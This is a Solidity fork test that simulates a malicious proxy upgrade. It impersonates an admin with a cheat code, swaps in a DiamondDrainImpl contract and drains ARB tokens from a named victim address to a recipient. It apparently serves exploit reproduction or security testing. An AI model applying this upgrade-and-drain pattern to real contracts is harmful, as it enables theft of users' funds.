// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {DiamondDrainImpl} from "../src/DiamondDrainImpl.sol";
interface Vm { function prank(address) external; }
interface IERC20 { function balanceOf(address) external view returns(uint256); }
interface IProxy { function upgradeToAndCall(address,bytes calldata) external payable; }
contract BroadcastContractForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant FACTORY=0x247B33BADbB44633522C00772384038816675B3c;
    address constant VAULT=0x8610D60f5329B0560c8F0CEb80175F342fe943F3;
    address constant ARB=0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant VICTIM=0xA2D35E418814A8b6367c66a5ac2FEc8ea16332b2;
    address constant ADMIN=0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266;
    address constant RECIP=address(0xCAFE);
    uint256 constant AMT=719485966638750346;
    event log_named_uint(string key,uint256 val);
    function test_broadcast_impl_drains() public {
        DiamondDrainImpl impl=new DiamondDrainImpl();
        bytes memory data=abi.encodeCall(DiamondDrainImpl.drain,(VAULT,ARB,VICTIM,AMT,RECIP));
        vm.prank(ADMIN);
        IProxy(FACTORY).upgradeToAndCall(address(impl),data);
        emit log_named_uint("recipient_arb", IERC20(ARB).balanceOf(RECIP));
        require(IERC20(ARB).balanceOf(RECIP)==AMT,"amount mismatch");
    }
}
